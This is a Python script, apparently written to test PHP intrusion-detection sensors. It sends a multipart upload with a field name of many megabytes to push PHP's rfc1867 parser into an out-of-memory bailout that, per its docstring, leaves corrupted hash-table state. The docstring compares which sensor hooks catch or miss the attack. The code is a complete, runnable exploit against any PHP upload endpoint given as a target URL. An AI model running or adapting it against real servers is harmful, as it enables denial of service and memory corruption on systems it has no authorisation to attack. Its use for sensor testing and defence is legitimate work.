#!/usr/bin/env python3
"""trigger-regvar-namebomb.py

Pressures PHP into OOM-bailout at rfc1867_register_variable_ex() by sending
a multipart/form-data part whose field *name* is many MB long.

Hook coverage (unpatched PHP, e.g. 8.5.4):

  session-callback hook (php2shell_sensor): MISS
      the name contains no "[]" sentinel and the callback's prefix check for
      "PHP_SESSION_UPLOAD_PROGRESS" does not match -- php_session_rfc1867_
      callback either returns early or is never entered.
  zend-bailout hook (php_sensor): FIRES on OOM, but
      - detect mode  = logs only, corruption still forms in the bailout
                       cleanup walk of the half-initialized hash-table slot
      - block mode (--mitigate-oom) = SIGKILL races the bailout cleanup;
                       the half-init bucket state exists at some point before
                       the signal is delivered to userspace
  rfc1867-variable hook (proposed): FIRES at uprobe entry, before the
      zend_string allocation is attempted; truncates var[128]=NUL in block
      mode; allocation succeeds small; no bailout.

Usage:
    ./trigger-regvar-namebomb.py http://target:port/upload.php [name_mb]

Default name_mb = 10.  Server needs:
    - multipart upload handler at the URL (any .php that reads $_POST or
      $_FILES is fine; the exploit is in the rfc1867 parser, not the app)
    - memory_limit around 128M so a 10 MB name + per-process baseline
      reaches the limit
"""
import sys, requests

def main():
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    target  = sys.argv[1]
    name_mb = int(sys.argv[2]) if len(sys.argv) > 2 else 10

    name = 'A' * (name_mb * 1024 * 1024)
    body = (
        b'--X\r\n'
        b'Content-Disposition: form-data; name="' + name.encode() + b'"\r\n\r\n'
        b'v\r\n--X--\r\n'
    )
    print(f'[*] POST {target}  name_len={len(name):,}  body_len={len(body):,}')
    r = requests.post(target,
        headers={'Content-Type': 'multipart/form-data; boundary=X'},
        data=body, timeout=30)
    print(f'[*] status={r.status_code}  resp_len={len(r.text)}')
    # 500 / empty body / connection reset == bailout reached.
    # 200 with a normal page == allocator rejected cleanly (threshold miss).

if __name__ == '__main__':
    main()
